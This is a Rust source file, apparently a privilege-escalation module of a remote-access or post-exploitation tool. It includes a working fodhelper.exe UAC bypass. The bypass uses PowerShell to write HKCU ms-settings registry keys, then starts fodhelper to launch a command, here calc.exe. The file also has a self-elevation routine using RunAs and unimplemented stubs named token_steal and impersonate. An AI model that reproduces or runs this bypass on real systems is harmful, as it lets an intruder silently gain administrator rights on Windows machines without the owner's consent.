// src/modules/privilege.rs
use serde_json::{json, Value};

pub fn whoami() -> Value {
    let out = std::process::Command::new("whoami").output();
    match out { Ok(o) => json!({"stdout": String::from_utf8_lossy(&o.stdout)}), Err(e) => json!({"error": e.to_string()}) }
}

pub fn is_admin() -> Value {
    let out = std::process::Command::new("net").args(["session"]).output();
    match out { Ok(o) => json!({"admin": o.status.success()}), Err(_) => json!({"admin": false}) }
}

pub fn uac_bypass() -> Value {
    // fodhelper.exe — простой UAC bypass (Windows 10/11)
    let ps = r#"New-Item "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force | Out-Null; Set-ItemProperty "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force; Set-ItemProperty "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(Default)" -Value "cmd /c start calc.exe" -Force; Start-Process "C:\Windows\System32\fodhelper.exe""#;
    let out = std::process::Command::new("powershell").args(["-NoProfile", "-Command", ps]).output();
    match out { Ok(o) => json!({"stdout": String::from_utf8_lossy(&o.stdout)}), Err(e) => json!({"error": e.to_string()}) }
}

pub fn elevate() -> Value {
    let exe = std::env::current_exe().unwrap_or_default().to_string_lossy().to_string();
    let ps = format!(r#"Start-Process -FilePath "{}" -Verb RunAs"#, exe);
    let out = std::process::Command::new("powershell").args(["-NoProfile", "-Command", &ps]).output();
    match out { Ok(_) => json!({"ok": true}), Err(e) => json!({"error": e.to_string()}) }
}

pub fn token_steal(_args: Value) -> Value { json!({"error": "not implemented"}) }
pub fn impersonate(_args: Value) -> Value { json!({"error": "not implemented"}) }
